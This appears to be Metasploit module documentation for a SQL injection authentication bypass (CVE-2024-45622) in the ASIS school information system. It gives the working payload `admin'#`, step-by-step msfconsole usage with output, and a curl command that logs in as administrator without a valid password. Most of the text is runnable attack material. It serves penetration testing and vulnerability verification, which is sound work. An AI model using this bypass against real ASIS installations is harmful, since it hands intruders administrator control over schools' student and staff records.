## Vulnerable Application

ASIS (Aplikasi Sistem Sekolah) is an Indonesian school information system built on
CodeIgniter 3. Versions **3.0.0 through 3.2.0** pass the `username` parameter of the
administrator login form (`/asispanel/login/cek`) directly into a SQL query without
parameter binding. An unauthenticated attacker can supply a payload such as `admin'#`
together with any password, comment out the password comparison and obtain an
authenticated administrator session.

The vulnerability was assigned **CVE-2024-45622** (CVSS 3.1: 9.8) and is documented in:

- <https://nvd.nist.gov/vuln/detail/CVE-2024-45622>
- <https://github.com/advisories/GHSA-8hxv-6g4p-2w59>
- <https://packetstormsecurity.com/files/181355/ASIS-3.2.0-SQL-Injection.html>

A minimal ASIS 3.2.0-compatible login flow for testing (vulnerable, patched and decoy
variants) is available in the [atoz-nuclei-templates repository](https://github.com/atoz-chevara/atoz-nuclei-templates/blob/main/scripts/lab_asis.py):

```bash
python3 lab_asis.py
# {"mode": "vuln", "url": "http://127.0.0.1:8099"}
# {"mode": "patched", "url": "http://127.0.0.1:8100"}
# {"mode": "decoy", "url": "http://127.0.0.1:8101"}
```

The lab binds to `127.0.0.1` only and models the HTTP behaviour of ASIS 3.2.0 (login page,
`POST /asispanel/login/cek`, redirect to `/asispanel/home`, authenticated dashboard).

## Verification Steps

1. Start `msfconsole`.
2. `use auxiliary/gather/asis_ci3_sqli_auth_bypass`
3. `set RHOSTS <target>`
4. `set RPORT 80` (or the port serving ASIS; enable `SSL` for HTTPS)
5. `set TARGETURI /` (base path if ASIS is installed in a subdirectory)
6. `run`

Against a vulnerable ASIS 3.2.0:

```
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > run
[*] Running module against 127.0.0.1
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. ASIS login page detected
[*] Attempting an authentication bypass as 'admin' using username "admin'#"
[+] Authentication bypass successful, the administrator dashboard is accessible as 'admin'
[*] Auxiliary module execution completed
```

The bypass is also recorded as a vulnerability in the framework database
(`vulns` table, reference `CVE-2024-45622`).

## Options

| Option | Description |
| --- | --- |
| `TARGETURI` | Base path to ASIS. Default: `/` |
| `USERNAME` | Administrator username to impersonate. Default: `admin` |
| `INJECTION` | SQL injection suffix appended to the username. Default: `'#` (`'-- ` also works on MySQL 5.x/8.x when followed by a space) |

## Scenarios

### ASIS 3.2.0 (vulnerable)

```
msf6 > use auxiliary/gather/asis_ci3_sqli_auth_bypass
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > set RHOSTS 192.0.2.10
RHOSTS => 192.0.2.10
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. ASIS login page detected
[*] Attempting an authentication bypass as 'admin' using username "admin'#"
[+] Authentication bypass successful, the administrator dashboard is accessible as 'admin'
[*] Auxiliary module execution completed
```

Confirming with curl before or after the module:

```bash
curl -i -s -c cookies.txt -X POST "http://192.0.2.10/asispanel/login/cek" \
  --data-urlencode "username=admin'#" \
  --data-urlencode "password=wrong" \
  --data "submit=LOGIN"
# HTTP/1.1 303 See Other
# Location: /asispanel/home
curl -s -b cookies.txt "http://192.0.2.10/asispanel/home" | grep -i "dashboard"
```

### ASIS 3.2.0 with the login query parameterised (patched)

```
msf6 auxiliary(gather/asis_ci3_sqli_auth_bypass) > run
[*] Running module against 192.0.2.11
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. ASIS login page detected
[*] Attempting an authentication bypass as 'admin' using username "admin'#"
[-] Auxiliary aborted due to failure: not-vulnerable: The login request was rejected with HTTP 200
[*] Auxiliary module execution completed
```

### Non-ASIS host

The `check` method fingerprints the ASIS login page (`Aplikasi Sistem Sekolah` plus a
form posting to `asispanel/login/cek`). Other web applications return
`The target does not appear to be running ASIS` and the module aborts.

## Confirmation

The module only reports success when the injected login is accepted **and** a subsequent
authenticated request to `/asispanel/home` returns a dashboard page (contains both a
logout link and dashboard/welcome markers). A response that merely reflects a "Logout"
string is not treated as a bypass, which avoids false positives on decoy login pages.
